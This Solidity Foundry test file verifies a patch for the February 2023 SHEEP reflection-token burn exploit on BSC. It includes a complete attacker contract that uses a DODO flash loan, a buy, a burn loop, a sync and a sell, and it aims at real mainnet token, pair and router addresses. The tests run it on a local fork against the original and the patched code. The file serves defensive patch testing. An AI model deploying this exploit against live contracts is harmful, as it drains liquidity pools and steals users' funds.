// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SHEEP (Feb 2023) reflection-token burn drain.
//
// The fix (patch/fix.diff): CoinToken._burn() converts the burned amount to reflection
// units at the current rate and takes it off both the burner's _rOwned and _rTotal (and
// _value off _tTotal, plus _tOwned for an excluded burner), so a burn no longer moves
// currentRate = _rTotal / _tTotal. The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/CoinToken.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-02-Sheep_exp --match-path test/Sheep_patch.sol -vv

interface IERC20Min {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ISheep is IERC20Min {
    function burn(uint256 amount) external;
}

interface IDVM {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPair {
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

ISheep constant SHEEP = ISheep(0x0025B42bfc22CbbA6c02d23d4Ec2aBFcf6E014d4);
IERC20Min constant WBNB = IERC20Min(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPair constant PAIR = IPair(0x912DCfBf1105504fB4FF8ce351BEb4d929cE9c24);
address constant DODO = 0x0fe261aeE0d1C4DFdDee4102E82Dd425999065F4;

/// The DeFiHackLabs attack from test/Sheep_exp.sol (testExploit + DPPFlashLoanCall), moved
/// into its own contract so it can run against both versions. Profit stays in this contract.
contract SheepAttacker {
    function run() external {
        IDVM(DODO).flashLoan(380 * 1e18, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        WBNBToSHEEP();
        while (SHEEP.balanceOf(address(PAIR)) > 2) {
            uint256 burnAmount = SHEEP.balanceOf(address(this));
            SHEEP.burn(burnAmount);
        }
        PAIR.sync();
        SHEEPToWBNB();
        WBNB.transfer(DODO, 380 * 1e18);
    }

    function WBNBToSHEEP() internal {
        WBNB.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(SHEEP);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WBNB.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    function SHEEPToWBNB() internal {
        SHEEP.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(SHEEP);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            SHEEP.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }
}

contract SheepPatchTest is Test {
    // The Playground runs the attack with a 60M gas limit (gasLimits.attack in the PoC config).
    uint256 constant ATTACK_GAS = 60_000_000;
    string constant PATCHED_RUNTIME = "patch/runtime/0x0025b42bfc22cbba6c02d23d4ec2abfcf6e014d4.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 25_543_755);
        vm.label(address(SHEEP), "SHEEP");
        vm.label(address(PAIR), "SHEEP/WBNB pair");
        vm.label(DODO, "DODO DPP");
    }

    function _applyPatch() internal {
        vm.etch(address(SHEEP), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _reserves() internal view returns (uint256 rSheep, uint256 rWbnb) {
        (uint112 r0, uint112 r1,) = PAIR.getReserves(); // token0 = SHEEP, token1 = WBNB
        return (r0, r1);
    }

    function _attack() internal returns (SheepAttacker attacker, bool ok) {
        attacker = new SheepAttacker();
        (ok,) = address(attacker).call{gas: ATTACK_GAS}(abi.encodeCall(SheepAttacker.run, ()));
    }

    /// Control: on the original token the burn loop collapses the pair's SHEEP balance and the
    /// attacker keeps ~16.39 WBNB.
    function test_vulnerable_burnLoopDrainsPair() public {
        (, uint256 wbnbBefore) = _reserves();
        (SheepAttacker attacker, bool ok) = _attack();
        assertTrue(ok, "attack should succeed on the original code");
        (uint256 sheepAfter, uint256 wbnbAfter) = _reserves();
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB reserve before", wbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB reserve after", wbnbAfter, 18);
        emit log_named_uint("vulnerable: pair SHEEP reserve after (wei)", sheepAfter);
        assertGt(WBNB.balanceOf(address(attacker)), 16 ether, "vulnerable pair should be drained");
    }

    /// The same attack against the patched token: burning no longer moves the pair's SHEEP
    /// balance, the loop never reaches sync()/sell, and the whole flash-loan transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 sheepBefore, uint256 wbnbBefore) = _reserves();
        uint256 pairWbnbBal = WBNB.balanceOf(address(PAIR));
        uint256 pairSheepBal = SHEEP.balanceOf(address(PAIR));
        uint256 dodoWbnb = WBNB.balanceOf(DODO);

        (SheepAttacker attacker, bool ok) = _attack();
        assertFalse(ok, "attack must revert (burn loop never ends)");

        (uint256 sheepAfter, uint256 wbnbAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WBNB reserve after", wbnbAfter, 18);
        emit log_named_decimal_uint("patched: pair SHEEP reserve after", sheepAfter, 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(wbnbAfter, wbnbBefore, "WBNB reserve untouched");
        assertEq(sheepAfter, sheepBefore, "SHEEP reserve untouched");
        assertEq(WBNB.balanceOf(address(PAIR)), pairWbnbBal, "pair WBNB balance untouched");
        assertEq(SHEEP.balanceOf(address(PAIR)), pairSheepBal, "pair SHEEP balance untouched");
        assertEq(WBNB.balanceOf(DODO), dodoWbnb, "DODO pool untouched");
    }

    /// The attack's key step in isolation (no gas cap): after buying, burning the whole balance
    /// once empties the burner but leaves the pair's balanceOf exactly where it was, so a
    /// sync() has nothing to commit.
    function test_patched_burnDoesNotMovePairBalance() public {
        _applyPatch();
        address eve = makeAddr("eve");
        _buy(eve, 380 ether);
        uint256 pairBal = SHEEP.balanceOf(address(PAIR));
        uint256 bal = SHEEP.balanceOf(eve);
        uint256 supply = SHEEP.totalSupply();
        assertGt(bal, 0, "eve bought SHEEP");

        vm.prank(eve);
        SHEEP.burn(bal);

        assertEq(SHEEP.balanceOf(eve), 0, "burner's whole balance is gone");
        assertEq(SHEEP.totalSupply(), supply - bal, "supply drops by the burned amount");
        assertEq(SHEEP.balanceOf(address(PAIR)), pairBal, "pair balanceOf unchanged by the burn");

        // A second burn has nothing left to burn and changes nothing.
        vm.prank(eve);
        SHEEP.burn(0);
        assertEq(SHEEP.balanceOf(address(PAIR)), pairBal, "pair balanceOf still unchanged");
        emit log_named_decimal_uint("burned", bal, 18);
        emit log_named_decimal_uint("pair SHEEP balanceOf before and after", pairBal, 18);
    }

    /// Honest use still works on the patched token: buy, burn part, transfer, sell back.
    function test_patched_buyBurnTransferSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        _buy(alice, 10 ether);
        uint256 got = SHEEP.balanceOf(alice);
        uint256 supply = SHEEP.totalSupply();
        assertGt(got, 0, "alice received SHEEP");

        uint256 burnAmt = got / 4;
        vm.prank(alice);
        SHEEP.burn(burnAmt);
        assertEq(SHEEP.totalSupply(), supply - burnAmt, "supply drops by the burned amount");
        assertApproxEqAbs(SHEEP.balanceOf(alice), got - burnAmt, 1, "alice's balance drops by the burned amount");

        vm.prank(alice);
        SHEEP.transfer(bob, got / 4);
        assertGt(SHEEP.balanceOf(bob), 0, "bob received SHEEP");

        uint256 left = SHEEP.balanceOf(alice);
        vm.startPrank(alice);
        SHEEP.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(SHEEP);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(left, 0, path, alice, block.timestamp);
        vm.stopPrank();
        assertGt(WBNB.balanceOf(alice), 0, "alice sold SHEEP for WBNB");
        emit log_named_decimal_uint("alice SHEEP bought for 10 WBNB", got, 18);
        emit log_named_decimal_uint("alice WBNB from selling the rest", WBNB.balanceOf(alice), 18);
    }

    function _buy(address who, uint256 wbnbIn) internal {
        deal(address(WBNB), who, wbnbIn);
        vm.startPrank(who);
        WBNB.approve(address(ROUTER), wbnbIn);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(SHEEP);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(wbnbIn, 0, path, who, block.timestamp);
        vm.stopPrank();
    }
}
